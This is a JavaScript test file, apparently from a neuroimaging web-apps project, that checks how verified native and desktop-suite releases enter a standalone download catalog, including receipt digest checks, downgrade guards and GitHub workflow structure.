import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { execFileSync } from 'node:child_process';
import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { runInNewContext } from 'node:vm';
import { JSDOM } from 'jsdom';
import YAML from 'yaml';
import { openStandalone } from '../packages/components/src/ui/renderStandalone.js';
import { loadAppsRegistry } from '../scripts/lib/apps-registry.mjs';
import { EMBEDDED_VERSION_SITES } from '../scripts/lib/app-versions.mjs';
import { nativeReleases, portableSpecs, portableSpecsAt } from '../scripts/lib/native-releases.mjs';
import {
  applyCatalogUpdate,
  catalogReleases,
  catalogUpdate,
  checkReceipt,
  checkUpdateAssets,
  COMPUTE_SERVER_ID,
  computeServerArchiveName,
  computeServerMetadataName,
  filterVerifiedUpdate,
  inheritHistoricalModelMetadata,
  parseCatalogReleaseArguments,
  parseReleases,
  releaseFromTag,
  scannerMarkerReconciliationUpdates,
  scannerPlatformUpdate,
  suiteReleases as registrySuiteReleases,
  unlistedReleases,
  unlistedScannerPlatforms,
} from '../scripts/lib/standalone-import.mjs';
import { buildSignedCatalogIndex, inspectArchiveScannerMarker } from '../scripts/lib/scanner-verify.mjs';
import { generateEd25519Keypair, signScannerCatalog } from '../scripts/scanner-catalog.mjs';
import { descriptorSha256 } from '../scripts/lib/scanner-descriptor.mjs';
import { verifyComputeReleaseDir } from '../scripts/verify-compute-release.mjs';
import { stubCommand } from '../test-utils/stub-command.mjs';

const CATALOG_DISPATCH = 'gh api "repos/$GITHUB_REPOSITORY/dispatches" -f event_type=standalone-catalog -f "client_payload[releases]=$RELEASE"';

async function workflow(name) {
  return YAML.parse(await readFile(new URL(`../.github/workflows/${name}`, import.meta.url), 'utf8'));
}

function asset(name, digit = 'a') {
  return { name, digest: `sha256:${digit.repeat(64)}`, size: 10, browser_download_url: `https://github.com/neurodesk/webapps/releases/download/x/${name}` };
}

const spec = {
  app: 'tool',
  run: 'input.nii.gz results',
  targets: {
    'linux-x64': { archive: 'tar.gz', executable: 'tool' },
    'windows-x64': { archive: 'zip', executable: 'tool.exe' },
    'macos-arm64': { archive: 'pkg', executable: 'tool' },
  },
};
const portable = nativeReleases(new Map([['tool', { packageDir: 'packages/elsewhere', spec }]]));
const archives = ['tool-0.2.20261006-linux-x64.tar.gz', 'tool-0.2.20261006-windows-x64.zip', 'tool-0.2.20261006-macos-arm64.pkg'];

function verifiedRelease(names, tag = 'tool-v0.2.20261006') {
  return { tag_name: tag, draft: false, prerelease: false, assets: names.flatMap((name) => [asset(name), asset(`${name}.validation.txt`, 'b')]) };
}

// A receipt as exes/node-cli writes it: "PASS <target>" and the archive's digest.
function passingReceipt(url) {
  const platform = /-(linux-x64|windows-x64|macos-arm64)\./.exec(url)[1];
  return `PASS ${platform}\narchive_sha256=${'a'.repeat(64)}\n`;
}

function update(catalog, release, natives = portable, value = 'tool@0.2.20261006', fetchText = async (url) => passingReceipt(url)) {
  return catalogUpdate(catalog, parseReleases([value]), { fetchRelease: async () => release, fetchText, nativeAt: () => natives });
}

test('a verified portable release becomes one download per target with its install commands', async () => {
  const catalog = { apps: { tool: { downloads: [] } } };
  const release = verifiedRelease(archives);
  release.assets.push(asset('tool-0.2.20261006-macos-arm64-adhoc.pkg'));
  const changes = await update(catalog, release);
  assert.deepEqual(catalog.apps.tool.downloads, [], 'computing an update writes nothing');
  applyCatalogUpdate(catalog, changes);
  const downloads = catalog.apps.tool.downloads;
  assert.deepEqual(downloads.map((download) => download.platform), ['linux-x64', 'macos-arm64', 'windows-x64'], 'sorted by platform, as registry/standalone.json lists them');
  assert.ok(downloads.every((download) => download.modelsIncluded && download.validationUrl.endsWith('.validation.txt')));
  assert.match(downloads[1].command, /^sudo installer -pkg tool-0\.2\.20261006-macos-arm64\.pkg -target \//);
});

test('portable downloads describe model bundling from their release specification', async (t) => {
  for (const [bundleModels, usesModels, expected, expectedText] of [
    [false, undefined, false, 'Download the archive for your platform. Models download when first used.'],
    [false, false, undefined, 'Download the archive for your platform.'],
    [true, undefined, true, 'Download the archive for your platform. Models are included.'],
    [undefined, undefined, true, 'Download the archive for your platform. Models are included.'],
  ]) {
    await t.test(`bundleModels=${bundleModels}, usesModels=${usesModels}`, async () => {
      const releaseSpec = { ...spec, bundleModels, ...(usesModels === undefined ? {} : { usesModels }) };
      const natives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: releaseSpec }]]));
      const catalog = { apps: { tool: { downloads: [{ kind: 'cli', platform: 'linux-x64', modelsIncluded: expected !== true }] } } };
      applyCatalogUpdate(catalog, await update(catalog, verifiedRelease(archives), natives));
      assert.deepEqual(catalog.apps.tool.downloads.map((download) => download.modelsIncluded), [expected, expected, expected]);
      if (expected === undefined) {
        assert.ok(catalog.apps.tool.downloads.every((download) => !Object.hasOwn(download, 'modelsIncluded')));
      }
      const dom = new JSDOM('<html><body></body></html>');
      try {
        const dialog = openStandalone({ title: 'Tool', app: { ...catalog.apps.tool, containers: [] } }, dom.window.document);
        const section = dialog.root.querySelector('section[aria-labelledby="standalone-downloads"]');
        assert.equal(section.querySelector('p').textContent, expectedText);
      } finally {
        dom.window.close();
      }
    });
  }
  await t.test('usesModels=false rejects bundleModels!=false', async () => {
    for (const bundleModels of [true, undefined]) {
      const releaseSpec = { ...spec, bundleModels, usesModels: false };
      const natives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: releaseSpec }]]));
      await assert.rejects(update({ apps: { tool: { downloads: [] } } }, verifiedRelease(archives), natives), /usesModels: false without bundleModels: false/);
    }
  });
  await t.test('usesModels rejects non-boolean values', async () => {
    const releaseSpec = { ...spec, bundleModels: false, usesModels: 'false' };
    const natives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: releaseSpec }]]));
    await assert.rejects(update({ apps: { tool: { downloads: [] } } }, verifiedRelease(archives), natives), /usesModels must be boolean/);
  });
  await t.test('refreshing a legacy bundleModels=false tag preserves model-free entries unless usesModels=true', async () => {
    const legacySpec = { ...spec, bundleModels: false };
    const legacyNatives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: legacySpec }]]));
    const modelFreeCatalog = { apps: { tool: { downloads: [{ kind: 'cli', platform: 'linux-x64' }] } } };
    applyCatalogUpdate(modelFreeCatalog, await update(modelFreeCatalog, verifiedRelease(archives), legacyNatives));
    assert.ok(modelFreeCatalog.apps.tool.downloads.every((download) => !Object.hasOwn(download, 'modelsIncluded')));

    const emptyCatalog = { apps: { tool: { downloads: [] } } };
    applyCatalogUpdate(emptyCatalog, await update(emptyCatalog, verifiedRelease(archives), legacyNatives));
    assert.deepEqual(emptyCatalog.apps.tool.downloads.map((download) => download.modelsIncluded), [false, false, false]);

    const explicitOnDemandNatives = nativeReleases(new Map([['tool', { packageDir: 'packages/tool', spec: { ...spec, bundleModels: false, usesModels: true } }]]));
    applyCatalogUpdate(modelFreeCatalog, await update(modelFreeCatalog, verifiedRelease(archives), explicitOnDemandNatives));
    assert.deepEqual(modelFreeCatalog.apps.tool.downloads.map((download) => download.modelsIncluded), [false, false, false]);

    const currentSpecs = new Map([
      ['tool', { packageDir: 'packages/tool', spec: { ...spec, bundleModels: false, usesModels: false } }],
      ['qsmbly', { packageDir: 'packages/qsmbly', spec: { ...spec, app: 'qsmbly', bundleModels: false } }],
    ]);
    const taggedSpecs = new Map([
      ['tool', { packageDir: 'packages/tool', spec: { ...spec, bundleModels: false } }],
      ['qsmbly', { packageDir: 'packages/qsmbly', spec: { ...spec, app: 'qsmbly', bundleModels: false } }],
    ]);
    const inherited = inheritHistoricalModelMetadata(taggedSpecs, currentSpecs);
    assert.equal(inherited.get('tool').spec.usesModels, false);
    assert.equal(inherited.get('qsmbly').spec.usesModels, undefined);
    const emptyInheritedCatalog = { apps: { tool: { downloads: [] } } };
    applyCatalogUpdate(emptyInheritedCatalog, await update(emptyInheritedCatalog, verifiedRelease(archives), nativeReleases(inherited)));
    assert.ok(emptyInheritedCatalog.apps.tool.downloads.every((download) => !Object.hasOwn(download, 'modelsIncluded')));
  });
});

test('incomplete, unverified, draft or prerelease releases never reach the catalog', async () => {
  const catalog = { apps: { tool: { downloads: [] } } };
  await assert.rejects(update(catalog, verifiedRelease(archives.slice(0, 2))), /lacks macos-arm64/);
  const unverified = verifiedRelease(archives);
  unverified.assets = unverified.assets.filter((item) => !item.name.endsWith('.zip.validation.txt'));
  await assert.rejects(update(catalog, unverified), /no validation receipt/);
  await assert.rejects(update(catalog, { ...verifiedRelease(archives), draft: true }), /not released yet/);
  await assert.rejects(update(catalog, { ...verifiedRelease(archives), prerelease: true }), /not released yet/);
  await assert.rejects(update(catalog, verifiedRelease(archives), new Map()), /ships no native command line/);
  assert.throws(() => parseReleases(['tool@latest']), /app@MAJOR\.MINOR\.YYYYMMDD/);
});

test('a receipt must pass the exact bytes released, and the catalog never moves to an older release', async () => {
  const catalog = { apps: { tool: { downloads: [] } } };
  const release = verifiedRelease(archives);
  await assert.rejects(update(catalog, release, portable, undefined, async (url) => passingReceipt(url).replace('a'.repeat(64), 'c'.repeat(64))), /validated different bytes/);
  await assert.rejects(update(catalog, release, portable, undefined, async () => ''), /records no SHA-256 of the archive/);
  await assert.rejects(update(catalog, release, portable, undefined, async (url) => passingReceipt(url).replace('PASS', 'FAIL')), /does not pass these exact bytes/);
  const rust = nativeReleases(new Map());
  const names = ['synthseg-0.2.20260910-macos-arm64.pkg'];
  const rustRelease = verifiedRelease(names, 'synthseg-v0.2.20260910');
  await assert.rejects(update({ apps: { synthseg: { downloads: [] } } }, rustRelease, rust, 'synthseg@0.2.20260910', async () => ' \n'), /records no SHA-256 of the archive/);
  await assert.rejects(update({ apps: { synthseg: { downloads: [] } } }, rustRelease, rust, 'synthseg@0.2.20260910', async () => `sha256: ${'c'.repeat(64)}\n`), /validated different bytes/);
  assert.ok(await update(catalog, release, portable, undefined, async (url) => passingReceipt(url).replace(/\n/g, '\r\n')), 'Windows line endings are the same receipt');
  const newer = await update(catalog, release);
  applyCatalogUpdate(catalog, newer);
  const older = structuredClone(newer);
  older[0].version = '0.1.20261001';
  for (const download of older[0].downloads) download.version = '0.1.20261001';
  applyCatalogUpdate(catalog, older);
  assert.ok(catalog.apps.tool.downloads.every((download) => download.version === '0.2.20261006'), 'a slow run for an older release keeps the newer entry');
});

test('Rust tools need every target and a receipt per archive, and keep their embedded-model note', async () => {
  const rust = nativeReleases(new Map());
  const catalog = { apps: { synthsr: { downloads: [{ kind: 'cli', platform: 'linux-x64', version: '0.3.20260910', modelsIncluded: true }] } } };
  assert.deepEqual(catalogReleases(catalog, rust), [{ id: 'synthsr', version: '0.3.20260910' }]);
  const names = ['synthsr-0.3.20260910-linux-x64.tar.gz', 'synthsr-0.3.20260910-windows-x64.zip', 'synthsr-0.3.20260910-macos-arm64.pkg'];
  await assert.rejects(update(catalog, verifiedRelease(names.slice(0, 1), 'synthsr-v0.3.20260910'), rust, 'synthsr@0.3.20260910'), /lacks/);
  const bare = { tag_name: 'synthsr-v0.3.20260910', draft: false, prerelease: false, assets: names.map((name) => asset(name)) };
  await assert.rejects(update(catalog, bare, rust, 'synthsr@0.3.20260910'), /no validation receipt/);
  applyCatalogUpdate(catalog, await update(catalog, verifiedRelease(names, 'synthsr-v0.3.20260910'), rust, 'synthsr@0.3.20260910', async () => `packaged CPU inference: ok\nsha256: ${'a'.repeat(64)}\n`));
  assert.ok(catalog.apps.synthsr.downloads.every((download) => download.modelsIncluded && !download.command));
});

// SynthSEG as it ships: the Rust workflow builds the Metal macOS installer and the portable Node release
// builds Linux and Windows. Before both started with the app release, the installer lagged at 0.2.20260910.
const nodeSpec = {
  app: 'synthseg',
  workflow: 'synthseg-portable.yml',
  run: 'input.nii.gz results',
  targets: {
    'linux-x64': { archive: 'tar.gz', executable: 'synthseg' },
    'windows-x64': { archive: 'zip', executable: 'synthseg.exe' },
  },
};
const split = nativeReleases(new Map([['synthseg', { packageDir: 'packages/synthseg', spec: nodeSpec }]]));

test('a tag from before the Rust SYNcro keeps its portable release source', () => {
  const targets = { 'linux-x64': { archive: 'tar.gz', executable: 'syncro' }, 'windows-x64': { archive: 'zip', executable: 'syncro.exe' }, 'macos-arm64': { archive: 'tar.gz', executable: 'syncro' } };
  const historical = nativeReleases(new Map([['syncro', { packageDir: 'packages/syncro', spec: { app: 'syncro', run: 'input.nii.gz results', targets } }]]));
  assert.deepEqual(historical.get('syncro').map((source) => source.portable), [true]);
  assert.deepEqual(nativeReleases(new Map()).get('syncro').map((source) => source.workflow), ['syncro-native.yml']);
  assert.equal(split.get('synthseg').length, 2, 'SynthSeg keeps both sources');
});
test('native SYNcro requires the installer and retains the catalog commands', async () => {
  const rust = nativeReleases(new Map());
  const catalog = { apps: { syncro: { downloads: [] } } };
  const tag = 'syncro-v1.0.20261124';
  const archives = ['syncro-1.0.20261124-linux-x64.tar.gz', 'syncro-1.0.20261124-windows-x64.zip'];
  const receipt = async () => `sha256: ${'a'.repeat(64)}\n`;
  await assert.rejects(update(catalog, verifiedRelease([...archives, 'syncro-1.0.20261124-macos-arm64.tar.gz'], tag),
    rust, 'syncro@1.0.20261124', receipt), /lacks macos-arm64/);
  const installer = 'syncro-1.0.20261124-macos-arm64.pkg';
  applyCatalogUpdate(catalog, await update(catalog, verifiedRelease([...archives, installer], tag),
    rust, 'syncro@1.0.20261124', receipt));
  const macos = catalog.apps.syncro.downloads.find((download) => download.platform === 'macos-arm64');
  assert.equal(macos.modelsIncluded, true);
  assert.equal(macos.command, `sudo installer -pkg ${installer} -target /\nsyncro self-check\nsyncro input.nii.gz results --threads 4`);
});
const rustMacos = Object.freeze({
  kind: 'cli',
  platform: 'macos-arm64',
  version: '0.2.20260910',
  url: 'https://github.com/neurodesk/webapps/releases/download/synthseg-v0.2.20260910/synthseg-0.2.20260910-macos-arm64.pkg',
  sha256: 'fe2e4c27c041c477b300b13a9c41e185720c8ac0f476052b24a2aae471b6eb70',
  bytes: 57289186,
  validationUrl: 'https://github.com/neurodesk/webapps/releases/download/synthseg-v0.2.20260910/synthseg-0.2.20260910-macos-arm64.pkg.validation.txt',
  modelsIncluded: true,
});
const nodeArchives = (version) => [`synthseg-${version}-linux-x64.tar.gz`, `synthseg-${version}-windows-x64.zip`];
const rustReceipt = async () => `sha256: ${'a'.repeat(64)}\npackaged CPU inference: ok\n`;

function synthsegCatalog() {
  return { apps: { synthseg: { downloads: [structuredClone(rustMacos)] } } };
}

async function synthsegUpdate(catalog, version, names, fetchText = async (url) => passingReceipt(url)) {
  return update(catalog, verifiedRelease(names, `synthseg-v${version}`), split, `synthseg@${version}`, fetchText);
}

test('each release source owns its platforms, and two owners for one platform cannot be declared', () => {
  const [rust, portableSource] = split.get('synthseg');
  assert.deepEqual([rust.workflow, rust.targets, rust.portable], ['synthseg-native.yml', ['macos-arm64'], false]);
  assert.deepEqual([portableSource.workflow, portableSource.targets, portableSource.publishInput], ['synthseg-portable.yml', ['linux-x64', 'windows-x64'], 'publish_release']);
  const overlapping = { ...nodeSpec, targets: { ...nodeSpec.targets, 'macos-arm64': { archive: 'pkg', executable: 'synthseg' } } };
  assert.throws(() => nativeReleases(new Map([['synthseg', { packageDir: 'packages/synthseg', spec: overlapping }]])), /synthseg: macos-arm64 claimed by both synthseg-native\.yml and synthseg-portable\.yml/);
  const sameWorkflow = { ...nodeSpec, workflow: undefined };
  assert.throws(() => nativeReleases(new Map([['synthseg', { packageDir: 'packages/synthseg', spec: sameWorkflow }]])), /two release sources share synthseg-native\.yml/);
});

test('a portable release adds its platforms and keeps the Rust macOS installer', async () => {
  const catalog = synthsegCatalog();
  const changes = await synthsegUpdate(catalog, '0.5.20261007', nodeArchives('0.5.20261007'));
  assert.deepEqual(changes.map(({ id, version, downloads }) => [id, version, downloads.map((download) => download.platform)]), [['synthseg', '0.5.20261007', ['linux-x64', 'windows-x64']]]);
  applyCatalogUpdate(catalog, changes);
  const downloads = catalog.apps.synthseg.downloads;
  assert.deepEqual(downloads.map((download) => [download.platform, download.version]), [['linux-x64', '0.5.20261007'], ['macos-arm64', '0.2.20260910'], ['windows-x64', '0.5.20261007']]);
  assert.deepEqual(downloads[1], rustMacos, 'the Rust entry survives byte for byte');
  assert.match(downloads[0].command, /^tar -xzf synthseg-0\.5\.20261007-linux-x64\.tar\.gz\n/);
  assert.deepEqual(catalogReleases(catalog, split), [{ id: 'synthseg', version: '0.2.20260910' }, { id: 'synthseg', version: '0.5.20261007' }]);
  const rustRelease = await synthsegUpdate(catalog, '0.2.20261001', ['synthseg-0.2.20261001-macos-arm64.pkg'], rustReceipt);
  assert.deepEqual(rustRelease[0].downloads.map((download) => download.platform), ['macos-arm64']);
  applyCatalogUpdate(catalog, rustRelease);
  assert.deepEqual(catalog.apps.synthseg.downloads.map((download) => [download.platform, download.version]), [['linux-x64', '0.5.20261007'], ['macos-arm64', '0.2.20261001'], ['windows-x64', '0.5.20261007']]);
  assert.ok(catalog.apps.synthseg.downloads[1].modelsIncluded, 'the Rust installer keeps its embedded-model note');

  const dom = new JSDOM('<html><body></body></html>');
  const dialog = openStandalone({ title: 'SynthSeg', app: { downloads: catalog.apps.synthseg.downloads, containers: [] } }, dom.window.document);
  const section = dialog.root.querySelector('section[aria-labelledby="standalone-downloads"]');
  assert.deepEqual([...section.querySelectorAll('h4')].map((node) => node.textContent.replace(/ · \d+ MB$/, '')), [
    'SynthSeg command line · Linux · x64',
    'SynthSeg command line · macOS · Apple silicon',
    'SynthSeg command line · Windows · x64',
  ]);
  assert.deepEqual([...section.querySelectorAll('a')].map((node) => node.href.split('/').at(-1)), ['synthseg-0.5.20261007-linux-x64.tar.gz', 'synthseg-0.2.20261001-macos-arm64.pkg', 'synthseg-0.5.20261007-windows-x64.zip']);
  assert.match(section.textContent, /Models are included\./);
  dom.window.close();
});

test('the downgrade guard compares a release only with its own source', async () => {
  const catalog = synthsegCatalog();
  applyCatalogUpdate(catalog, await synthsegUpdate(catalog, '0.5.20261007', nodeArchives('0.5.20261007')));
  applyCatalogUpdate(catalog, await synthsegUpdate(catalog, '0.5.20261001', nodeArchives('0.5.20261001')));
  assert.deepEqual(catalog.apps.synthseg.downloads.map((download) => download.version), ['0.5.20261007', '0.2.20260910', '0.5.20261007'], 'an older portable release keeps the newer one');
  applyCatalogUpdate(catalog, await synthsegUpdate(catalog, '0.2.20260901', ['synthseg-0.2.20260901-macos-arm64.pkg'], rustReceipt));
  assert.equal(catalog.apps.synthseg.downloads[1].version, '0.2.20260910', 'an older Rust release keeps the newer installer');
  applyCatalogUpdate(catalog, await synthsegUpdate(catalog, '0.2.20261001', ['synthseg-0.2.20261001-macos-arm64.pkg'], rustReceipt));
  assert.equal(catalog.apps.synthseg.downloads[1].version, '0.2.20261001', 'a newer Rust release replaces its installer though the app version is higher');
  catalog.apps.synthseg.downloads[2].version = '0.5.20261002';
  assert.throws(() => applyCatalogUpdate(catalog, [{ id: 'synthseg', version: '0.5.20261008', downloads: [{ kind: 'cli', platform: 'linux-x64', version: '0.5.20261008' }, { kind: 'cli', platform: 'windows-x64', version: '0.5.20261008' }] }]), /mix versions/);
});

test('one tag can carry both sources, and each source it carries must be complete', async () => {
  const catalog = synthsegCatalog();
  const both = [...nodeArchives('0.5.20261007'), 'synthseg-0.5.20261007-macos-arm64.pkg'];
  const receipt = async (url) => (url.includes('.pkg') ? rustReceipt() : passingReceipt(url));
  const changes = await synthsegUpdate(catalog, '0.5.20261007', both, receipt);
  assert.deepEqual(changes.map(({ downloads }) => downloads.map((download) => download.platform)), [['macos-arm64'], ['linux-x64', 'windows-x64']]);
  assert.equal(changes[0].downloads[0].command, undefined, 'the Rust installer gets no portable install command');
  applyCatalogUpdate(catalog, changes);
  assert.deepEqual(catalog.apps.synthseg.downloads.map((download) => [download.platform, download.version]), [['linux-x64', '0.5.20261007'], ['macos-arm64', '0.5.20261007'], ['windows-x64', '0.5.20261007']]);
  await assert.rejects(synthsegUpdate(catalog, '0.5.20261007', nodeArchives('0.5.20261007').slice(0, 1)), /lacks windows-x64/);
  const stale = [...nodeArchives('0.5.20261007'), 'synthseg-0.2.20260910-macos-arm64.pkg'];
  await assert.rejects(synthsegUpdate(catalog, '0.5.20261007', stale, receipt), /synthseg-0\.2\.20260910-macos-arm64\.pkg: release synthseg-v0\.5\.20261007 expects synthseg-0\.5\.20261007-macos-arm64\./);
  const twice = ['synthseg-0.5.20261007-macos-arm64.pkg', 'synthseg-0.5.20261007-macos-arm64.zip'];
  await assert.rejects(synthsegUpdate(catalog, '0.5.20261007', twice, rustReceipt), /has two macos-arm64 archives/);
  const shasum = async () => `${'c'.repeat(64)}  dist/synthseg-0.5.20261007-macos-arm64.pkg\n`;
  await assert.rejects(synthsegUpdate(catalog, '0.5.20261007', ['synthseg-0.5.20261007-macos-arm64.pkg'], shasum), /validated different bytes/, 'a shasum line naming the archive binds the receipt to its bytes');
  await assert.rejects(synthsegUpdate(catalog, '0.5.20261007', []), /has no command-line archives/);
  assert.throws(() => catalogReleases({ apps: { synthseg: { downloads: [{ kind: 'cli', platform: 'linux-x64', version: '0.5.20261007' }] } } }, nativeReleases(new Map())), /no release source builds linux-x64/);
});

test('every receipt records the archive digest, and a line naming a file binds it to that file', () => {
  const name = 'greedy-0.3.20261008-linux-x64.tar.gz';
  const digest = 'a'.repeat(64);
  const rust = { portable: false };
  const check = (text) => checkReceipt({ name, digest, platform: 'linux-x64', native: rust, text });
  assert.doesNotThrow(() => check(`PASS: identity reslice\nsha256: ${digest}  ${name}\n`), 'Greedy\'s receipt line');
  assert.doesNotThrow(() => check(`${digest}  dist/${name}\n`), 'SynthSEG\'s shasum line');
  assert.doesNotThrow(() => check(`sha256: ${digest}\n`), 'SynthSR\'s line');
  assert.throws(() => check('PASS: identity reslice\n'), /records no SHA-256 of the archive/, 'a non-empty receipt without a digest');
  assert.throws(() => check(`sha256: ${digest}  greedy-0.3.20260915-linux-x64.tar.gz\n`), /records no SHA-256 of the archive/, 'a receipt renamed from an older archive');
  assert.throws(() => check(`${'b'.repeat(64)}  ${name}\n`), /validated different bytes/);
  assert.doesNotThrow(() => check(`model: x.onnx sha256 ${'c'.repeat(64)}\nsha256: ${digest}  ${name}\n`), 'other files\' digests are not the archive\'s');
});

test('an archive re-uploaded between computing and publishing an update blocks the commit', async () => {
  const catalog = { apps: { tool: { downloads: [] } } };
  const release = verifiedRelease(archives);
  const changes = await update(catalog, release);
  await checkUpdateAssets(changes, async () => release);
  const reuploaded = structuredClone(release);
  reuploaded.assets[0].digest = `sha256:${'d'.repeat(64)}`;
  await assert.rejects(checkUpdateAssets(changes, async () => reuploaded), /tool-0\.2\.20261006-linux-x64\.tar\.gz: release tool-v0\.2\.20261006 no longer serves the bytes this update verified/);
  const resized = structuredClone(release);
  resized.assets[2].size += 1;
  await assert.rejects(checkUpdateAssets(changes, async () => resized), /no longer serves/);
  const removed = { ...release, assets: release.assets.slice(2) };
  await assert.rejects(checkUpdateAssets(changes, async () => removed), /no longer serves/);
});

// A suite release as scripts/desktop/publish.mjs leaves it: archives, a model pack in parts reused from an
// earlier suite, and the catalog entry describing them.
function suiteReleases(version = '0.28.20261014') {
  const tag = `webapps-v${version}`;
  const file = (name, digit, onTag = tag) => ({ name, digest: `sha256:${digit.repeat(64)}`, size: 10, browser_download_url: `https://github.com/neurodesk/webapps/releases/download/${onTag}/${name}` });
  const record = ({ name, digest, browser_download_url }) => ({ url: browser_download_url, sha256: digest.slice(7) });
  const zip = file(`webapps-${version}-mac-arm64.zip`, 'a');
  const install = file('webapps-0.27.20261012-models.tar.gz.install.txt', 'b', 'webapps-v0.27.20261012');
  const part = file('webapps-0.27.20261012-models.tar.gz.part01', 'c', 'webapps-v0.27.20261012');
  const suite = {
    version,
    apps: [{ id: 'tool', version: '0.2.20261006' }],
    downloads: [{ kind: 'desktop', platform: 'macos-arm64', version, bytes: 10, ...record(zip) }],
    models: { kind: 'models', platform: 'any', version: '0.27.20261012', ...record(install), parts: [{ filename: part.name, bytes: 10, ...record(part) }] },
  };
  const catalogAsset = file('standalone-catalog.json', 'd');
  return {
    suite,
    releases: {
      [tag]: { tag_name: tag, draft: false, prerelease: false, assets: [zip, catalogAsset] },
      'webapps-v0.27.20261012': { tag_name: 'webapps-v0.27.20261012', draft: false, prerelease: false, assets: [install, part] },
    },
    fetchText: async (url) => {
      assert.equal(url, catalogAsset.browser_download_url);
      return JSON.stringify({ apps: {}, suites: { neuro: suite } });
    },
  };
}

const suites = new Map([['webapps', 'neuro'], ['msk-webapps', 'msk']]);

test('a released desktop suite replaces its catalogue suite entry, never with an older one', async () => {
  const { suite, releases, fetchText } = suiteReleases();
  const fetchRelease = async (tag) => releases[tag];
  const msk = { version: '0.30.20261020', downloads: [] };
  const catalog = { apps: { tool: { downloads: [] } }, suites: { neuro: { version: '0.10.20260918', downloads: [] }, msk } };
  const changes = await catalogUpdate(catalog, parseReleases(['webapps@0.28.20261014']), { fetchRelease, fetchText, nativeAt: () => new Map(), suites });
  assert.deepEqual(changes, [{ id: 'webapps', version: '0.28.20261014', catalog: 'neuro', suite }]);
  await checkUpdateAssets(changes, fetchRelease);
  applyCatalogUpdate(catalog, changes);
  assert.deepEqual(catalog.suites, { neuro: suite, msk });
  const older = suiteReleases('0.27.20261012');
  applyCatalogUpdate(catalog, [{ id: 'webapps', version: '0.27.20261012', catalog: 'neuro', suite: older.suite }]);
  assert.equal(catalog.suites.neuro.version, '0.28.20261014');
  assert.deepEqual(releaseFromTag('webapps-v0.28.20261014'), { id: 'webapps', version: '0.28.20261014' });
  const first = { apps: {} };
  applyCatalogUpdate(first, [{ id: 'msk-webapps', version: '0.31.20261021', catalog: 'msk', suite: msk }]);
  assert.deepEqual(first.suites, { msk });
  assert.deepEqual(registrySuiteReleases(await loadAppsRegistry()), new Map([['webapps', 'neuro'], ['msk-webapps', 'msk'], ['microscopy-webapps', 'microscopy'], ['preclinical-webapps', 'preclinical'], ['dermatology-webapps', 'dermatology'], ['dental-webapps', 'dental'], ['genomics-webapps', 'genomics'], ['datascience-webapps', 'datascience'], ['omop-webapps', 'omop']]));
});

test('a suite release is read for its own catalogue only', async () => {
  const { releases, fetchText } = suiteReleases();
  const update = catalogUpdate({ apps: {} }, parseReleases(['webapps@0.28.20261014']), { fetchRelease: async (tag) => releases[tag], fetchText, nativeAt: () => new Map(), suites: new Map([['webapps', 'msk']]) });
  await assert.rejects(update, /webapps: release webapps-v0\.28\.20261014 describes msk suite undefined/);
});

test('a suite entry must match its release and every file it lists', async () => {
  const update = (releases, fetchText) => catalogUpdate({ apps: {} }, parseReleases(['webapps@0.28.20261014']), { fetchRelease: async (tag) => releases[tag], fetchText, nativeAt: () => new Map(), suites });
  const draft = suiteReleases();
  draft.releases['webapps-v0.28.20261014'].draft = true;
  await assert.rejects(update(draft.releases, draft.fetchText), /not released yet/);
  const unlisted = suiteReleases();
  unlisted.releases['webapps-v0.28.20261014'].assets.pop();
  await assert.rejects(update(unlisted.releases, unlisted.fetchText), /no standalone-catalog\.json/);
  const mislabelled = suiteReleases();
  await assert.rejects(update(mislabelled.releases, async () => JSON.stringify({ suites: { neuro: { ...mislabelled.suite, version: '0.27.20261012' } } })), /describes neuro suite 0\.27\.20261012/);
  const reuploaded = suiteReleases();
  reuploaded.releases['webapps-v0.27.20261012'].assets[1].digest = `sha256:${'e'.repeat(64)}`;
  await assert.rejects(update(reuploaded.releases, reuploaded.fetchText), /part01: release webapps-v0\.27\.20261012 does not serve the bytes/);
  const intact = suiteReleases();
  const changes = await update(intact.releases, intact.fetchText);
  intact.releases['webapps-v0.28.20261014'].assets[0].digest = `sha256:${'e'.repeat(64)}`;
  await assert.rejects(checkUpdateAssets(changes, async (tag) => intact.releases[tag]), /mac-arm64\.zip: release webapps-v0\.28\.20261014 does not serve the bytes/);
  // Partial commit-time verification drops a changed suite while keeping healthy suites in the batch.
  const healthy = suiteReleases('0.29.20261015');
  const healthyChanges = await catalogUpdate({ apps: {} }, parseReleases(['webapps@0.29.20261015']), { fetchRelease: async (tag) => healthy.releases[tag], fetchText: healthy.fetchText, nativeAt: () => new Map(), suites });
  const merged = { ...intact.releases, ...healthy.releases };
  const droppedNames = [];
  const { verified, dropped } = await filterVerifiedUpdate([...changes, ...healthyChanges], async (tag) => merged[tag], { onDrop: (entry) => droppedNames.push(`${entry.id}@${entry.version}`) });
  assert.deepEqual(droppedNames, ['webapps@0.28.20261014']);
  assert.equal(dropped.length, 1);
  assert.deepEqual(verified, healthyChanges);
  await assert.rejects(filterVerifiedUpdate(changes, async (tag) => intact.releases[tag]), /No release in the batch still serves its verified bytes/);
});

test('the nightly suite release announces every succeeded suite in one catalog dispatch', async () => {
  const standalone = await workflow('standalone.yml');
  const suiteFlow = await workflow('desktop-suite.yml');
  const publish = suiteFlow.jobs.publish;
  assert.equal(publish.permissions.contents, 'write');
  assert.ok(publish.steps.some((step) => (step.run || '').includes('node scripts/desktop/publish.mjs')));
  assert.ok(!publish.steps.some((step) => (step.run || '').includes(CATALOG_DISPATCH)), 'publish suite legs do not dispatch one catalog run each');
  assert.ok(publish.steps.some((step) => step.uses?.startsWith('actions/upload-artifact@') && step.with?.name === 'published-suite-${{ inputs.catalog }}'), 'publish records each succeeded suite as an artifact');
  const announce = standalone.jobs.announce;
  assert.ok(announce, 'standalone.yml has a fan-in announce job');
  assert.deepEqual(announce.needs, ['bundle', 'suite']);
  assert.match(announce.if, /needs\.suite\.result == 'success' \|\| needs\.suite\.result == 'failure'/, 'announce runs even if one suite leg failed so succeeded suites are still listed');
  assert.equal(announce.permissions.contents, 'write');
